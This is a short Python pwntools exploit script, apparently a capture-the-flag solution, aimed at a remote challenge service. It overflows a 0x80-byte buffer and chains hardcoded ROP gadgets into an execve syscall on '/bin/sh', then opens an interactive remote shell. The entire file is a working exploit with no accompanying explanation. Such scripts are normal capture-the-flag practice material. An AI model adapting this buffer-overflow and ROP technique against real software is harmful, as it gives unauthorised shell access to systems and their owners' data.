from pwn import*
context.arch="amd64"
import shutil
context.terminal = [shutil.which('kitty'), 'sh', '-c']
b="./main"
#l = libc = ELF("./libc.so.6")
elf = e = context.binary = ELF(b)
DEBUG=0 # 0 remote , 1 local , 2 local + gdb
nc="nc pwn.securinets.tn 9005"
r=nc.split(" ")
if DEBUG==1:
    p=process(b)
elif DEBUG==2:
    p=gdb.debug(b,"""
    b* main + 158
    c
    """)
else:
    p=remote(r[1],int(r[2]),ssl=False)



def sys(rax,rdi,rsi,rdx):
    return p64(poprax)+p64(rax)+p64(poprdi)+p64(rdi)+p64(poprsi)+p64(rsi)+p64(poprdx)+p64(rdx)+p64(syscall)


offset= 0x80


poprax = 0x000000000042091e
poprdx=0x0000000000464c02
poprsi=0x000000000041d7e0
poprdi=0x000000000041db8c
syscall = 0x0000000000468649

got = 0x41c130

bss = 0x526800



payload = b"a"*offset + p64(bss) + p64(poprdi) + p64(bss) +p64(got) +sys(59,bss,0,0)

p.sendline(payload)



p.sendline(b"/bin/sh\x00")


p.interactive()